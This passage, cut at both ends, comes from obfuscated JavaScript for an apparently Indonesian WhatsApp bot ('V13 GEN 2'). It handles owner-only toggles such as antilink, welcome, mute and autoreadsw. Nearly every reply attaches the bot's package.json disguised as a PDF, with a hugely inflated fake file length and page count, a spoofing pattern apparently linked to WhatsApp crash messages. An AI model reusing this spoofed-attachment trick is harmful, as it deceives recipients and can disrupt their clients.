                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            } else {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + 'on/off' + "\n",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
          }
        }
        break;
      case "autoreadsw":
        {
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "on/off" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0xb5f727 = _0x316a70.toLowerCase();
          if (_0xb5f727 == 'on') {
            if (global.db.settings.readsw == true) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "*Autoreadsw* sudah aktif!",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            global.db.settings.readsw = true;
            return _0x160d38.reply("Berhasil menyalakan *autoreadsw*");
          } else {
            if (_0xb5f727 == "off") {
              if (global.db.settings.readsw == false) {
                return _0x160d38.reply("*Autoreadsw* tidak aktif!");
              }
              global.db.settings.readsw = false;
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Berhasil mematikan *autoreadsw*",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            } else {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "on/off" + "\n",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
          }
        }
        break;
      case "welcome":
        {
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "on/off" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x183171 = _0x316a70.toLowerCase();
          if (_0x183171 == 'on') {
            if (global.db.groups[_0x160d38.chat].welcome == true) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "*Welcome* di grup ini sudah aktif!",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            global.db.groups[_0x160d38.chat].welcome = true;
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Berhasil menyalakan *welcome* di grup ini",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          } else {
            if (_0x183171 == 'off') {
              if (global.db.groups[_0x160d38.chat].welcome == false) {
                return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'text': "*Welcome* di grup ini tidak aktif!",
                  'contextInfo': {
                    'document': fs.readFileSync('./package.json'),
                    'filename': "depayy",
                    'mimetype': "application/pdf",
                    'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                    'pageCount': 0xa675d7,
                    'mentionedJid': [_0x160d38.sender],
                    'externalAdReply': {
                      'showAdAttribution': true,
                      'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                      'body': '☀',
                      'previewType': "PHOTO",
                      'thumbnail': _0x65189a,
                      'sourceUrl': ''
                    }
                  }
                }, {
                  'quoted': _0x1b4be7
                });
              }
              global.db.groups[_0x160d38.chat].welcome = false;
              return _0x160d38.reply("Berhasil mematikan *welcome* di grup ini");
            } else {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "on/off" + "\n",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
          }
        }
        break;
      case 'antilink':
        {
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "on/off" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x5d7ac8 = _0x316a70.toLowerCase();
          if (_0x5d7ac8 == 'on') {
            if (global.db.groups[_0x160d38.chat].antilink == true) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "*Antilink* di grup ini sudah aktif!",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            if (global.db.groups[_0x160d38.chat].antilink2 == true) {
              global.db.groups[_0x160d38.chat].antilink2 = false;
            }
            global.db.groups[_0x160d38.chat].antilink = true;
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Berhasil menyalakan *antilink* di grup ini",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          } else {
            if (_0x5d7ac8 == "off") {
              if (global.db.groups[_0x160d38.chat].antilink == false) {
                return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'text': "*Antilink* di grup ini tidak aktif!",
                  'contextInfo': {
                    'document': fs.readFileSync('./package.json'),
                    'filename': "depayy",
                    'mimetype': "application/pdf",
                    'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                    'pageCount': 0xa675d7,
                    'mentionedJid': [_0x160d38.sender],
                    'externalAdReply': {
                      'showAdAttribution': true,
                      'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                      'body': '☀',
                      'previewType': "PHOTO",
                      'thumbnail': _0x65189a,
                      'sourceUrl': ''
                    }
                  }
                }, {
                  'quoted': _0x1b4be7
                });
              }
              global.db.groups[_0x160d38.chat].antilink = false;
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Berhasil mematikan *antilink* di grup ini",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            } else {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "on/off" + "\n",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
          }
        }
        break;
      case 'antilink2':
        {
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + 'on/off' + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x5714f5 = _0x316a70.toLowerCase();
          if (_0x5714f5 == 'on') {
            if (global.db.groups[_0x160d38.chat].antilink2 == true) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "*Antilink2* di grup ini sudah aktif!",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            if (global.db.groups[_0x160d38.chat].antilink == true) {
              global.db.groups[_0x160d38.chat].antilink = false;
            }
            global.db.groups[_0x160d38.chat].antilink2 = true;
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Berhasil menyalakan *antilink2* di grup ini",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          } else {
            if (_0x5714f5 == "off") {
              if (global.db.groups[_0x160d38.chat].antilink2 == false) {
                return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'text': "*Antilink2* di grup ini tidak aktif!",
                  'contextInfo': {
                    'document': fs.readFileSync('./package.json'),
                    'filename': "depayy",
                    'mimetype': "application/pdf",
                    'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                    'pageCount': 0xa675d7,
                    'mentionedJid': [_0x160d38.sender],
                    'externalAdReply': {
                      'showAdAttribution': true,
                      'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                      'body': '☀',
                      'previewType': "PHOTO",
                      'thumbnail': _0x65189a,
                      'sourceUrl': ''
                    }
                  }
                }, {
                  'quoted': _0x1b4be7
                });
              }
              global.db.groups[_0x160d38.chat].antilink2 = false;
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Berhasil mematikan *antilink2* di grup ini",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            } else {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "on/off" + "\n",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
          }
        }
        break;
      case 'mute':
        {
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + 'on/off' + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          let _0x4fbfbb = _0x316a70.toLowerCase();
          if (_0x4fbfbb == 'on') {
            if (global.db.groups[_0x160d38.chat].mute == true) {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "*Mute* di grup ini sudah aktif!",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
            global.db.groups[_0x160d38.chat].mute = true;
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "Berhasil menyalakan *mute* di grup ini",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          } else {
            if (_0x4fbfbb == "off") {
              if (global.db.groups[_0x160d38.chat].mute == false) {
                return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                  'text': "*Mute* di grup ini tidak aktif!",
                  'contextInfo': {
                    'document': fs.readFileSync('./package.json'),
                    'filename': "depayy",
                    'mimetype': "application/pdf",
                    'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                    'pageCount': 0xa675d7,
                    'mentionedJid': [_0x160d38.sender],
                    'externalAdReply': {
                      'showAdAttribution': true,
                      'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                      'body': '☀',
                      'previewType': "PHOTO",
                      'thumbnail': _0x65189a,
                      'sourceUrl': ''
                    }
                  }
                }, {
                  'quoted': _0x1b4be7
                });
              }
              global.db.groups[_0x160d38.chat].mute = false;
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "Berhasil mematikan *mute* di grup ini",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            } else {
              return _0x5e8bb6.sendMessage(_0x160d38.chat, {
                'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "on/off" + "\n",
                'contextInfo': {
                  'document': fs.readFileSync('./package.json'),
                  'filename': "depayy",
                  'mimetype': "application/pdf",
                  'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                  'pageCount': 0xa675d7,
                  'mentionedJid': [_0x160d38.sender],
                  'externalAdReply': {
                    'showAdAttribution': true,
                    'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                    'body': '☀',
                    'previewType': "PHOTO",
                    'thumbnail': _0x65189a,
                    'sourceUrl': ''
                  }
                }
              }, {
                'quoted': _0x1b4be7
              });
            }
          }
        }
        break;
      case "blacklist":
      case "blacklistjpm":
      case "blgc":
        {
          if (!_0x160d38.isGroup) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.group,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x19b9ff) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': mess.owner,
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
                'mentionedJid': [_0x160d38.sender],
                'externalAdReply': {
                  'showAdAttribution': true,
                  'title': "𝐕𝟏𝟑 𝐆𝐄𝐍 𝟐",
                  'body': '☀',
                  'previewType': "PHOTO",
                  'thumbnail': _0x65189a,
                  'sourceUrl': ''
                }
              }
            }, {
              'quoted': _0x1b4be7
            });
          }
          if (!_0x316a70) {
            return _0x5e8bb6.sendMessage(_0x160d38.chat, {
              'text': "\n ❌\nContoh: " + (_0x22efe9 + _0x585090) + " " + "on/off" + "\n",
              'contextInfo': {
                'document': fs.readFileSync('./package.json'),
                'filename': "depayy",
                'mimetype': "application/pdf",
                'fileLength': 0x4b3b4ca85a86c4000000000000000000,
                'pageCount': 0xa675d7,
